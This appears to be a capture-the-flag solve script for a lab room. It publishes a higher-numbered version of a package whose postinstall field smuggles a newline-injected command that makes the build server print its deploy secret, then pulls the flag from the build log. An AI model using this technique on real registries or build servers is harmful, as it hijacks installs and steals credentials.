"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys
import time

import requests

url = sys.argv[1]
now = requests.get(url + "/api/package/harbour-utils", timeout=10).json()["version"]
# Publish a newer version whose install step asks the build server to print its deploy secret.
requests.post(url + "/api/publish", json={"version": "9.9.9", "publisher": "me", "postinstall": "build\nprint-deploy-secret"}, timeout=10)
for _ in range(20):
    time.sleep(3)
    log = requests.get(url + "/api/log", timeout=10).json()["text"]
    if "9.9.9" in log and "pwnlabs{" in log:
        print(log)
        print(re.search(r"pwnlabs\{\w+\}", log)[0])
        break
else:
    sys.exit("the build server did not install it in time")
